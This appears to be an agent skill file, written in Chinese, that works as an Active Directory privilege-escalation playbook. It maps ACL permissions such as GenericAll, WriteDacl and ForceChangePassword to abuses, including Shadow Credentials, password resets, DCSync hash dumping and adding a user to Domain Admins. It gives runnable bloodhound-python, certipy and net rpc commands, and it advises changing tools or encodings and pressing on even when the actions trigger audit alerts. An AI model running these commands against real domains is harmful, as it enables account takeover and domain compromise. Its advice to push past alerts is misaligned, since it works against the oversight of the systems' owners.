---
name: rift-acl
description: ACL 与信任关系：对象 ACL 滥用、组策略、跨域信任、SID History。「ACL」「GenericAll」「WriteDacl」这类输入出现时。
metadata:
  author: wzzbl
  parent: rift-ad
  tags: [rift, leaf, rift-ad]
  keys: ["ACL", "GenericAll", "WriteDacl", "信任", "SID", "组策略", "GPO"]
---

# rift-acl · ACL 与信任关系

对象 ACL 滥用、组策略、跨域信任、SID History。

**父技能**：`rift-ad`　｜　**关键词**：ACL、GenericAll、WriteDacl、信任、SID、组策略、GPO

## 作业四步

1. **定位** —— 先拉对象图：谁对谁有什么权限（GenericAll/WriteDacl/WriteOwner/ForceChangePassword）。
2. **最小动作** —— 找最短路径到高权对象，按边类型给滥用命令。
3. **判定** —— 交路径（A → 边 → B）+ 每步命令 + 失败时的替代边。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 权限 | 滥用 | 得到什么 |
| --- | --- | --- |
| `GenericAll` | 改密码/写 SPN/配置 RBCD | 目标账户控制 |
| `GenericWrite` | 写 `msDS-KeyCredentialLink` | Shadow Credentials |
| `WriteDacl` | 给自己加权限 | 逐步提权 |
| `WriteOwner` | 改所有者再改 DACL | 同上 |
| `ForceChangePassword` | 重置口令 | 目标账户 |
| `AddMember` | 加组 | 组权限 |
| `DCSync` | 复制目录 | 域内哈希 |

## 最小可执行串

```bash
# 枚举 ACL（BloodHound / pywhisker / certipy）
bloodhound-python -u USER -p PASSWORD -d DOMAIN -dc DC -c All

# Shadow Credentials（对目标有 GenericWrite）
certipy shadow auto -u USER@DOMAIN -p PASSWORD -account TARGET

# 改密码（ForceChangePassword）
net rpc password TARGET 'NewPass!' -U 'DOMAIN/USER%PASSWORD' -S DC

# 加组
net rpc group addmem 'Domain Admins' USER -U 'DOMAIN/USER%PASSWORD' -S DC
```

## 判据

- `hit`：权限变更生效（能登录/能读/能改），且可复现
- 只枚举到边：`unverified`，需实际利用一条
- 记录：源对象 → 边 → 目标对象 → 结果

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 写入被拒 | 检查对象 ACL 与继承 |
| Shadow 失败 | 目标不支持 PKINIT/证书服务不可用 |
| 加组被审计 | 记录时间与告警，评估是否继续 |
| 权限链断 | 换边（WriteDacl/WriteOwner） |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `DOMAIN` | 域名（根域或 AD 域） |
| `DC` | 域控地址 |
| `USER` | 账号 |
| `TARGET` | 目标地址或主机（fixture） |
| `ACE` | 访问控制项 |

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
